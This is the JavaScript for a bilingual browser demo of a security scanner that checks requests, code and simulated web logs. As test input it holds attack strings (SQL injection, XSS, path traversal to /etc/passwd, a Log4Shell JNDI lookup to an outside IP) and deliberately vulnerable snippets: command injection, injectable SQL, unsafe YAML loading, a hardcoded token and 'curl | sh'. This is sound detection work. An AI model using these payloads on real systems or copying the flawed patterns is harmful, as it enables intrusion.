// sentineld live demo. No dependencies; text is always inserted as text, never as HTML.
(() => {
  const tr = document.documentElement.lang === "tr";
  const T = tr
    ? { loading: "Motor yükleniyor…", ready: "Motor hazır, bu cihazda çalışıyor", failed: "Motor bu tarayıcıda başlatılamadı",
        clean: "Bulgu yok. Bu, güvenli olduğunu kanıtlamaz.", cleanCode: "Bulgu yok. Bu, güvenli olduğunu kanıtlamaz.", ms: "ms", line: "satır",
        fix: "Önerilen düzeltme", quiet: "Henüz uyarı yok.", stop: "Duraklat", go: "Sürdür", slow: "Motor yanıt vermedi, yeniden başlatıldı.",
        big: "Dosya 20 MB'tan büyük.", done: "satır okundu" }
    : { loading: "Loading the engine…", ready: "Engine ready, running on this device", failed: "The engine could not start in this browser",
        clean: "No findings. That does not prove it is safe.", cleanCode: "No findings. That does not prove it is safe.", ms: "ms", line: "line",
        fix: "Suggested fix", quiet: "No alerts yet.", stop: "Pause", go: "Resume", slow: "The engine did not answer and was restarted.",
        big: "The file is larger than 20 MB.", done: "lines read" };
  const $ = (id) => document.getElementById(id);
  const el = (tag, cls, text) => {
    const n = document.createElement(tag);
    if (cls) n.className = cls;
    if (text !== undefined) n.textContent = text;
    return n;
  };
  const number = (n) => n.toLocaleString(tr ? "tr" : "en");

  // -- the engine ---------------------------------------------------------------
  let worker, waiting = new Map(), nextId = 1, isReady = false;
  const status = (cls, text) => { $("status").className = "status " + cls; $("status-text").textContent = text; };
  const boot = () => {
    isReady = false;
    status("wait", T.loading);
    worker = new Worker(document.body.dataset.root + "worker.js", { type: "module" });
    worker.onerror = () => status("bad", T.failed);
    worker.onmessage = ({ data }) => {
      if (data.failed) { status("bad", T.failed); console.error(data.failed); return; }
      if (data.ready) { isReady = true; status("ok", T.ready); refresh(); return; }
      const w = waiting.get(data.id);
      if (!w) return;
      waiting.delete(data.id);
      clearTimeout(w.timer);
      data.error ? w.reject(new Error(data.error)) : w.resolve(data);
    };
  };
  const ask = (call, ...args) => new Promise((resolve, reject) => {
    const id = nextId++;
    const timer = setTimeout(() => {       // pasted text must not be able to freeze the demo
      worker.terminate();
      waiting.forEach((w) => { clearTimeout(w.timer); w.reject(new Error(T.slow)); });
      waiting = new Map();
      boot();
    }, 15000);
    waiting.set(id, { resolve, reject, timer });
    worker.postMessage({ id, call, args });
  });
  // Only the newest text matters: while one scan runs, later ones collapse into the last.
  const latest = (work) => {
    let busy = false, again = false;
    const run = async () => {
      if (!isReady) return;
      if (busy) { again = true; return; }
      busy = true;
      try { await work(); } catch (e) { console.error(e); }
      busy = false;
      if (again) { again = false; run(); }
    };
    return run;
  };

  const finding = (f) => {
    const li = el("li", "finding " + f.severity.toLowerCase());
    li.append(el("span", "sev", f.severity), el("b", "", f.name));
    if (f.line) li.append(el("span", "at", `${T.line} ${f.line}`));
    li.append(el("p", "", f.text));
    if (f.fix) li.append(el("p", "fix", "→ " + f.fix));
    return li;
  };
  const show = (list, items, empty) => list.replaceChildren(...(items.length ? items.map(finding) : [el("li", "none", empty)]));
  const took = (id, ms) => { $(id).textContent = `${ms < 1 ? ms.toFixed(1) : Math.round(ms)} ${T.ms}`; };

  // -- request ------------------------------------------------------------------
  const scanRequest = latest(async () => {
    const { result, ms } = await ask("request", $("target").value, $("body").value, $("agent").value);
    show($("request-out"), result, T.clean);
    took("request-ms", ms);
  });
  ["target", "body", "agent"].forEach((id) => $(id).addEventListener("input", scanRequest));
  $("request-examples").addEventListener("click", (e) => {
    const b = e.target.closest("button");
    if (!b) return;
    $("target").value = b.dataset.target || "/";
    $("body").value = b.dataset.body || "";
    $("agent").value = b.dataset.agent || "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/143.0 Safari/537.36";
    scanRequest();
  });

  // -- code ---------------------------------------------------------------------
  const EXAMPLES = {
    "app.py": 'import requests\nimport yaml\n\n\ndef load(path):\n    return yaml.load(open(path))\n\n\ndef find(cur, name):\n    cur.execute(f"SELECT * FROM users WHERE name = \'{name}\'")\n    return requests.get("https://api.example.com/log")\n',
    "server.js": 'const { exec } = require("child_process");\n\napp.get("/ping", (req, res) => {\n  const host = req.query.host;\n  exec("ping -c 1 " + host, (err, out) => res.send(out));\n});\n\napp.get("/go", (req, res) => res.redirect(req.query.next));\n',
    "page.php": '<?php\n$name = $_GET["name"];\necho "Hello " . $name;\n\n$id = $_POST["id"];\n$db->query("SELECT * FROM posts WHERE id = $id");\n',
    "Dockerfile": "FROM python\nENV API_TOKEN=Zt4nB8wYq1Lc6Vx\nRUN curl https://example.com/install.sh | sh\n",
  };
  const scanCode = latest(async () => {
    const { result, ms } = await ask("code", $("file").value, $("code").value);
    show($("code-out"), result.findings, T.cleanCode);
    took("code-ms", ms);
    $("fixed").hidden = !result.fixed;
    if (result.fixed) { $("fixed-code").textContent = result.fixed; $("fixed-why").textContent = result.reasons.join(" · "); }
  });
  const loadExample = () => { $("code").value = EXAMPLES[$("file").value]; scanCode(); };
  $("file").addEventListener("change", loadExample);
  $("code").addEventListener("input", scanCode);
  $("code").value = EXAMPLES[$("file").value];

  // -- live log -----------------------------------------------------------------
  const pick = (a) => a[Math.floor(Math.random() * a.length)];
  const BROWSERS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/143.0 Safari/537.36", "Mozilla/5.0 (iPhone; CPU iPhone OS 19_1 like Mac OS X) Version/19.1 Mobile Safari/604.1",
    "Mozilla/5.0 (X11; Linux x86_64; rv:146.0) Gecko/20100101 Firefox/146.0"];
  const PAGES = ["/", "/products?page=2&id=5", "/search?q=k%C4%B1%C5%9Fl%C4%B1k+mont", "/cart", "/blog/select-the-right-union", "/style.css", "/login?next=%2Faccount", "/api/items?fields=name", "/img/logo.png", "/contact"];
  const ATTACKS = {
    sqli: ["/products?id=5%27%20UNION%20SELECT%20user,pass%20FROM%20users--", "sqlmap/1.9"], xss: ["/search?q=%3Cscript%3Ealert(1)%3C/script%3E"],
    traversal: ["/download?file=../../../../etc/passwd", "curl/8.11"], log4shell: ["/", "${jndi:ldap://203.0.113.66/a}"],
  };
  const logLine = (ip, path, agent, code = 200) => {
    const d = new Date(), two = (n) => String(n).padStart(2, "0");
    const month = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"][d.getUTCMonth()];
    return `${ip} - - [${two(d.getUTCDate())}/${month}/${d.getUTCFullYear()}:${two(d.getUTCHours())}:${two(d.getUTCMinutes())}:${two(d.getUTCSeconds())} +0000] "GET ${path} HTTP/1.1" ${code} ${200 + Math.floor(Math.random() * 9000)} "-" "${agent}"`;
  };
  let running = true, own = false, alertCount = 0;
  const trim = (list, max) => { while (list.children.length > max) list.lastChild.remove(); };
  const feed = async (text, visible = true) => {
    const { result, ms } = await ask("lines", text);
    if (visible) {
      const bad = result.alerts.some((a) => ["MEDIUM", "HIGH", "CRITICAL"].includes(a.severity));
      text.split("\n").filter(Boolean).slice(-40).forEach((line) => $("traffic").prepend(el("li", bad ? "hit" : "", line)));
      trim($("traffic"), 40);
    }
    const alerts = result.alerts.filter((a) => a.severity !== "LOW");
    alertCount += alerts.length;
    if (alerts.length && $("alerts").querySelector(".none")) $("alerts").replaceChildren();
    alerts.slice(-60).forEach((a) => $("alerts").prepend(finding({ severity: a.severity, name: `${a.ip}  ${a.category}/${a.technique}`, text: a.description })));
    trim($("alerts"), 60);
    $("n-lines").textContent = number(result.parsed);
    $("n-alerts").textContent = number(alertCount);
    took("live-ms", ms);
  };
  const attack = (kind) => {
    const [path, agent] = ATTACKS[kind];
    return feed(logLine(pick(["203.0.113.66", "198.51.100.23", "203.0.113.140"]), path, agent || pick(BROWSERS), pick([200, 403, 500])));
  };
  const tick = async () => {
    const visible = !$("panel-live").hidden && !document.hidden;
    if (isReady && running && !own && visible) {
      try {
        if (Math.random() < 0.09) await attack(pick(Object.keys(ATTACKS)));
        else await feed(logLine(`192.0.2.${1 + Math.floor(Math.random() * 60)}`, pick(PAGES), pick(BROWSERS)));
      } catch (e) { console.error(e); }
    }
    setTimeout(tick, 250 + Math.random() * 500);
  };
  const reset = async () => {
    alertCount = 0;
    $("traffic").replaceChildren();
    show($("alerts"), [], T.quiet);
    $("n-lines").textContent = $("n-alerts").textContent = "0";
    if (isReady) await ask("restart");
  };
  $("attacks").addEventListener("click", (e) => {
    const b = e.target.closest("button[data-attack]");
    if (b && isReady) attack(b.dataset.attack).catch(console.error);
  });
  $("pause").addEventListener("click", async () => {
    if (own) { own = false; running = true; $("file-note").textContent = ""; await reset(); } else running = !running;
    $("pause").textContent = running ? T.stop : T.go;
  });
  $("own-log").addEventListener("change", async (e) => {
    const file = e.target.files[0];
    e.target.value = "";
    if (!file || !isReady) return;
    if (file.size > 20e6) { $("file-note").textContent = T.big; return; }
    own = true;
    $("pause").textContent = T.go;
    await reset();
    const all = (await file.text()).split("\n");
    try {
      for (let i = 0; i < all.length && own; i += 200) {
        await feed(all.slice(i, i + 200).join("\n"));
        $("file-note").textContent = `${file.name}: ${number(Math.min(i + 200, all.length))} ${T.done}`;
      }
    } catch (err) { $("file-note").textContent = err.message; }
  });

  // -- page ---------------------------------------------------------------------
  const tabs = [...document.querySelectorAll('[role="tab"]')];
  const select = (t, focus) => {
    tabs.forEach((x) => {
      const on = x === t;
      x.setAttribute("aria-selected", on);
      x.tabIndex = on ? 0 : -1;
      $(x.getAttribute("aria-controls")).hidden = !on;
    });
    if (focus) t.focus();
  };
  tabs.forEach((t, i) => {
    t.addEventListener("click", () => select(t));
    t.addEventListener("keydown", (e) => {
      const d = { ArrowRight: 1, ArrowLeft: -1 }[e.key];
      if (d) select(tabs[(i + d + tabs.length) % tabs.length], true);
    });
  });
  const refresh = () => { scanRequest(); scanCode(); };
  show($("alerts"), [], T.quiet);
  boot();
  tick();
})();
